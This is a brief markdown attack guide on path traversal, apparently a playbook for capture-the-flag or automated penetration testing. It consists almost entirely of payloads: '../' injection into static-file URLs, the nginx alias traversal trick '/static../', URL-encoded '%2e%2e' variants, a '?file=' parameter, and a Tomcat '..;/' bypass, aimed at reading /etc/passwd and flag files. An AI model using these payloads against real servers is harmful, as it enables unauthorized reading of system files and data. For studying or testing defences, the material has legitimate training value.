# Attack Guide: Path Traversal
Tags: path_traversal, path traversal, directory traversal, nginx alias

## Strategy
1. Look for URLs that serve static files or map paths: /static/X, /files/X, /download/X, /assets/X.
2. Inject ../ into the path segment: /static/../etc/passwd, /files/../../flag.txt.
3. Nginx alias traversal bug: /static../flag.txt (no slash before ..).
4. URL-encoded variants: /%2e%2e/flag.txt, /static/%2e%2e/%2e%2e/flag.txt.
5. Also try as params: ?file=../../../flag.txt combined with URL path approach.

## Nginx Alias Traversal
- /static../etc/passwd
- /files..//flag.txt
- /api/..;/admin (Tomcat path normalization bypass)
- /%2e%2e/, /..%2F, /%2e%2e%2F (URL-encoded variants)
